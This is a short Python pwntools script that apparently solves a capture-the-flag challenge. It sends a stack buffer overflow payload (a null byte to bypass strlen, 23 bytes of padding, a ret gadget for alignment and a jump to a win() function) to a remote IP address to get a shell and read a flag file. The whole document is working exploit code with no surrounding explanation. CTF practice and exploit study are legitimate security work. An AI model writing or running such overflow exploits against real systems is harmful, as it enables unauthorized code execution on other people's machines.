from pwn import *

host = '34.48.173.44'
port = 5000

# Function addresses
win_addr = 0x4011f6
ret_gadget = 0x4012d4  # ret instruction for stack alignment

# Construct payload
# 1 byte for null byte to bypass strlen
# 23 bytes of padding to reach the return address (16 bytes local + 8 bytes saved RBP)
# Then return to a 'ret' gadget for 16-byte stack alignment before calling system() in win()
# Then return to win()
payload = b'\x00' + b'A' * 23 + p64(ret_gadget) + p64(win_addr)

def solve():
    try:
        # io = process('./chall') # Local testing
        io = remote(host, port)
        
        io.sendlineafter(b'name: ', payload)
        
        # We should now have a shell
        io.sendline(b'cat flag.txt')
        
        # Interactive mode to see result and interact if needed
        io.interactive()
        
    except Exception as e:
        print(f"An error occurred: {e}")

if __name__ == "__main__":
    solve()